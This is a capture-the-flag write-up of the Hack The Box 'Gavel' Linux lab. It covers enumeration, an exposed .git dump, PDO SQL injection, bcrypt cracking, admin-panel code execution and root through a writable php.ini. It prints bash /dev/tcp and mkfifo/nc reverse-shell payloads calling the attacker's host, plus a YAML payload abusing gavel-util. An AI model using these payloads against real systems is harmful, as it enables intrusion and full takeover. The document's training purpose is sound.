---
title: "HTB Gavel: Linux Machine Writeup"
date: 2025-12-03 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Medium
tags: [htb, linux, walkthrough, privilege-escalation, sql-injection, pdo, git-dumper, hash-cracking, php-ini, gavel-util, ssh, nmap, rustscan, dirsearch, ffuf]
description: "HTB Gavel Linux machine walkthrough :  enumeration, Git exposure via .git directory, PDO prepared statement SQL injection, bcrypt hash cracking, admin panel RCE, and gavel-util php.ini privilege escalation to root."
image:
  path: /assets/img/posts/htb-gavel/cover.png
  alt: HTB Gavel cover image
---

> Machine: [Gavel](https://app.hackthebox.com/machines/Gavel) (HTB Linux)
> Notion: [Gavel](https://app.notion.com/p/2bece541ac8980e6b245f856b6dec266)

## Difficulty: Medium

## Enumeration

### Rustscan

```text
rustscan -a 10.10.11.97 -- -sVC -A -T4
```

```text
Open 10.10.11.97:22
Open 10.10.11.97:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 1f:de:9d:84:bf:a1:64:be:1f:36:4f:ac:3c:52:15:92 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBN/Hhg1nYlWGdi109d6k/OXFg0xbLVuEho3xQqX/DkRDPQ5Y9P6l2XLkbsSscgiQIq3/bHeX6T4mLci0/I/kHeI=
|   256 70:a5:1a:53:df:d1:d0:73:3e:9d:90:ad:c1:aa:b4:19 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMYFumAaeF6fOwurP+3zFG7iyLB1XC40te7RWDNVze0x
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://gavel.htb/
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.52 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/3%OT=22%CT=%CU=33024%PV=Y%DS=2%DC=T%G=N%TM=6930357A
OS:%P=x86_64-pc-linux-gnu)SEQ(SP=108%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)OPS(
OS:O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11
OS:NW7%O6=M552ST11NW7%O6=M552ST11NW7%O6=M552ST11NW7%O6=M552ST11NW7%O6=M552ST11NW7
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)
Uptime guess: 47.205 days (since Fri Oct 17 13:39:26 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: Host: gavel.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- Apache httpd `2.4.52`
- OpenSSH `8.9p1`
- Supported Methods: `GET HEAD POST OPTIONS`

### PORT 80 HTTP

![Gavel screenshot 1](/assets/img/posts/htb-gavel/gavel-01.png)

- Login
- Register
- UserNames
- Php application

### Register page

![Gavel screenshot 2](/assets/img/posts/htb-gavel/gavel-02.png)

### Dirseach

```text
dirsearch -u http://gavel.htb -x 404
```

```text
[18:49:15] Starting:
[18:49:23] 301 -  305B  - /.git  ->  http://gavel.htb/.git/
[18:49:23] 200 -    3B  - /.git/COMMIT_EDITMSG
[18:49:23] 200 -   23B  - /.git/HEAD
[18:49:23] 200 -  136B  - /.git/config
[18:49:23] 200 -  240B  - /.git/info/exclude
[18:49:23] 200 -   73B  - /.git/description
[18:49:24] 301 -  315B  - /.git/logs/refs  ->  http://gavel.htb/.git/logs/refs/
[18:49:24] 200 -  616B  - /.git/
[18:49:24] 200 -  407B  - /.git/branches/
[18:49:24] 200 -  422B  - /.git/logs/refs/heads/master
[18:49:24] 200 -  454B  - /.git/info/
[18:49:24] 200 -  486B  - /.git/logs/
[18:49:24] 200 -  422B  - /.git/logs/HEAD
[18:49:24] 200 -  670B  - /.git/hooks/
[18:49:25] 301 -  321B  - /.git/logs/refs/heads  ->  http://gavel.htb/.git/logs/refs/heads/
[18:49:25] 301 -  316B  - /.git/refs/heads  ->  http://gavel.htb/.git/refs/heads/
[18:49:25] 200 -   41B  - /.git/refs/heads/master
[18:49:25] 301 -  315B  - /.git/refs/tags  ->  http://gavel.htb/.git/refs/tags/
[18:49:25] 200 -  467B  - /.git/refs/
[18:49:27] 403 -  274B  - /.ht_wsr.txt
[18:49:27] 200 -  219KB - /.git/index
[18:49:27] 403 -  274B  - /.htaccess.bak1
[18:49:27] 403 -  274B  - /.htaccess.orig
[18:49:27] 403 -  274B  - /.htaccess.sample
[18:49:27] 403 -  274B  - /.htaccess.save
[18:49:27] 403 -  274B  - /.htaccess_sc
[18:49:27] 403 -  274B  - /.htaccess_orig
[18:49:27] 403 -  274B  - /.htaccess_extra
[18:49:27] 403 -  274B  - /.htaccessBAK
[18:49:27] 403 -  274B  - /.htaccessOLD
[18:49:27] 403 -  274B  - /.htaccessOLD2
[18:49:27] 403 -  274B  - /.htm
[18:49:27] 403 -  274B  - /.html
[18:49:27] 403 -  274B  - /.htpasswd_test
[18:49:27] 403 -  274B  - /.httr-oauth
[18:49:27] 403 -  274B  - /.htpasswds
[18:49:28] 403 -  274B  - /.php
[18:49:52] 302 -    0B  - /admin.php  ->  index.php
[18:50:16] 301 -  307B  - /assets  ->  http://gavel.htb/assets/
[18:50:17] 200 -  515B  - /assets/
[18:50:17] 301 -  309B  - /includes  ->  http://gavel.htb/includes/
[18:50:17] 403 -  274B  - /includes/
[18:50:18] 200 -    3KB - /index.php
[18:50:18] 200 -    3KB - /index.php/login/
[18:50:18] 200 -    1KB - /login.php
[18:50:18] 302 -    0B  - /logout.php  ->  index.php
[18:50:18] 200 -    1KB - /register.php
[18:50:18] 403 -  274B  - /server-status/
[18:50:18] 403 -  274B  - /server-status
```

- Git files

### Subdomain Enumeration

```text
ffuf -u http://gavel.htb -w ~/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -H "Host:FUZZ.gavel.htb" -mc all -fw 20
```

```text
________________________________________________

 :: Method           : GET
 :: URL              : http://gavel.htb
 :: Wordlist         : FUZZ: /home/kali/SecLists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.gavel.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: all
 :: Filter           : Response words: 20
________________________________________________

#www                    [Status: 400, Size: 301, Words: 26, Lines: 11, Duration: 366ms]
#mail                   [Status: 400, Size: 301, Words: 26, Lines: 11, Duration: 277ms]
:: Progress: [19966/19966] :: Job [1/1] :: 105 req/sec :: Duration: [0:03:35] :: Errors: 0 ::
```

### Git Dump

![Gavel screenshot 3](/assets/img/posts/htb-gavel/gavel-03.png)

![Gavel screenshot 4](/assets/img/posts/htb-gavel/gavel-04.png)

- Email: sado@gavel.com

[Novel SQL Injection Technique in PDO Prepared Statements](https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/)

### PDO Prepared SQLI

![Gavel screenshot 5](/assets/img/posts/htb-gavel/gavel-05.png)

![Gavel screenshot 6](/assets/img/posts/htb-gavel/gavel-06.png)

## John crack the Hash

```text
┌──(kali㉿kali)-[~/htb/gavel/GitDump/output]
└─$ john hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
midnight1        (?)
1g 0:00:00:28 DONE (2025-12-04 00:17) 0.03450g/s 106.2p/s 106.2c/s 106.2C/s iamcool..milena
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

- UserName: `auctioneer`

### Admin Panel

![Gavel screenshot 7](/assets/img/posts/htb-gavel/gavel-07.png)

```text
system("bash -c 'bash -i >& /dev/tcp/$bidder/4444 0>&1'"); return true;
```

```text
┌──(kali㉿kali)-[~/htb/gavel/GitDump/output]
└─$ penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 →  127.0.0.1 • 192.168.142.200 • 172.17.0.1 • 10.10.14.247
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] Got reverse shell from gavel~10.10.11.97-Linux-x86_64 😍 Assigned SessionID <1>
[+] Attempting to upgrade shell to PTY...
[+] Got reverse shell from gavel~10.10.11.97-Linux-x86_64 😍 Assigned SessionID <2>
[+] Attempting to upgrade shell to PTY...
[+] Shell upgraded successfully using /usr/bin/python3! 💪
[+] Shell upgraded successfully using /usr/bin/python3! 💪
[+] Interacting with session [1], Shell Type: PTY, Menu key: F12
[+] Logging to /home/kali/.penelope/sessions/gavel~10.10.11.97-Linux-x86_64/2025_12_04-00_26_45-381.log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@gavel:/var/www/html/gavel/includes$ ls -la
total 36
drwxr-xr-x 2 www-data www-data 4096 Sep 20 13:45 .
drwxr-xr-x 6 www-data www-data 4096 Oct  3 18:35 ..
-rw-rw-r-- 1 www-data www-data   18 Sep 11 06:47 .htaccess
-rwxr-xr-x 1 www-data www-data  541 Sep 11 06:47 auction.php
-rwxr-xr-x 1 www-data www-data 3770 Sep 11 06:47 auction_watcher.php
-rwxr-xr-x 1 www-data www-data 2744 Sep 11 06:47 bid_handler.php
-rwxr-xr-x 1 www-data www-data  310 Sep 11 06:47 config.php
-rwxr-xr-x 1 www-data www-data  348 Sep 11 06:47 db.php
-rwxr-xr-x 1 www-data www-data  965 Sep 11 06:47 session.php
www-data@gavel:/var/www/html/gavel/includes$
```

### Shell as Auctioneer

```text
www-data@gavel:/var/www/html/gavel$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin:/usr/sbin/nologin
systemd-resolve:x:102:103::/run/systemd:/usr/sbin:/usr/sbin/nologin
messagebus:x:103:104::/run/systemd:/usr/sbin:/usr/sbin/nologin
systemd-timesync:x:104:105::/run/systemd:/usr/sbin:/usr/sbin/nologin
pollinate:x:105:1::/var/cache/pollinate:/bin/false
syslog:x:106:113::/home/syslog:/usr/sbin:/usr/sbin/nologin
uuidd:x:107:114::/run/uuidd:/usr/sbin:/usr/sbin/nologin
tcpdump:x:108:115::/nonexistent:/usr/sbin:/usr/sbin/nologin
tss:x:109:116:TPM software stack,,,:/var/lib/tpm:/bin/false
fwupd-refresh:x:111:118:fwupd-refresh user,,,:/run/systemd:/usr/sbin:/usr/sbin/nologin
usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin:/usr/sbin/nologin
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
vboxadd:x:998:1::/var/run/vboxadd:/bin/false
mysql:x:110:119:MySQL Server,,,:/nonexistent:/bin/false
auctioneer:x:1001:1002::/home/auctioneer:/bin/bash
sshd:x:113:65534::/run/sshd:/usr/sbin:/usr/sbin/nologin
_laurel:x:997:997::/var/log/laurel:/usr/sbin:/usr/sbin/nologin
www-data@gavel:/var/www/html/gavel$ su - auctioneer
Password:
auctioneer@gavel:~$
```

## Privilege Escalation

- While Enumeration we found this tools
- which as user `1001` we are in the group to run this tool

```text
/usr/local/bin/gavel-util
```

```text
auctioneer@gavel:~$ /usr/local/bin/gavel-util
Usage: /usr/local/bin/gavel-util <cmd> [options]
Commands:
  submit <file>           Submit new items (YAML format)
  stats                   Show Auction stats
  invoice                 Request invoice
auctioneer@gavel:~$ /usr/local/bin/gavel-util stats
=================== GAVEL AUCTION DASHBOARD ===================

[Active Auctions]
ID   Item Name                      Current Bid   Ends In
242  Helmet of Thought Suppression  903           00:56
243  Amulet of Slight Luck          675           01:41
244  Ethereal Tax Token             652           02:12

[Recently Ended Auctions]
ID   Item Name                      Final Price   Winner
239  One-Way Portal Key             9999          auctioneer
241  Potion of Eternal Wakefulness  844           None
240  Boots of Slight Speed          657           None
```

```text
auctioneer@gavel:/opt/gavel/.config/php$ cat php.ini
engine=On
display_errors=On
display_startup_errors=On
log_errors=Off
error_reporting=E_ALL
open_basedir=/opt/gavel
memory_limit=32M
max_execution_time=3
max_input_time=10
disable_functions=exec,shell_exec,system,passthru,popen,proc_open,proc_close,pcntl_exec,pcntl_fork,dl,ini_set,eval,assert,create_function,preg_replace,unserialize,extract,file_get_contents,fopen,include,require,require_once,include_once,fsockopen,pfsockopen,stream_socket_client
scan_dir=
allow_url_fopen=Off
allow_url_include=Off
```

- Found this `php.ini`
- We can see that in here `disable_functions=` Is blocking php functions that execute system commands are blocked
- We need to disable that line run commands either swapping out or Commenting out

```text
auctioneer@gavel:/opt/gavel/.config/php$ /usr/local/bin/gavel-util submit /tmp/ini_comment.yaml
cat << 'EOF' > /tmp/final_pwn.yaml
name: "Exploit"
description: "test item"
image: "test.png"
price: 1000
rule_msg: "test message"
rule: "chmod('/opt/gavel/.config/php/php.ini', 04777); return true;"
EOF
```

```text
/usr/local/bin/gavel-util submit /tmp/final_pwn.yaml
```

- Now we have write option over `php.ini`

```text
auctioneer@gavel:/opt/gavel/.config/php$ cat php.ini
engine=On
display_errors=On
display_startup_errors=On
log_errors=Off
error_reporting=E_ALL
open_basedir=/opt/gavel
memory_limit=32M
max_execution_time=3
max_input_time=10
#disable_functions=exec,shell_exec,system,passthru,popen,proc_open,proc_close,pcntl_exec,pcntl_fork,dl,ini_set,eval,assert,create_function,preg_replace,unserialize,extract,file_get_contents,fopen,include,require,require_once,include_once,fsockopen,pfsockopen,stream_socket_client
scan_dir=
allow_url_fopen=On
allow_url_include=On
```

- Comment that line
- Run php system command for revshell

```text
auctioneer@gavel:/opt/gavel/.config/php$ cat << 'EOF' > /tmp/ini_comment.yaml
name: "Exploit2"
description: "test item"
image: "test.png"
price: 1000
rule_msg: "test message"
rule: system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.247 5555 >/tmp/f"); return true;
EOF
```

```text
/usr/local/bin/gavel-util submit /tmp/ini_comment.yaml
```

### Shell as root

![Gavel screenshot 8](/assets/img/posts/htb-gavel/gavel-08.png)

PWNED!!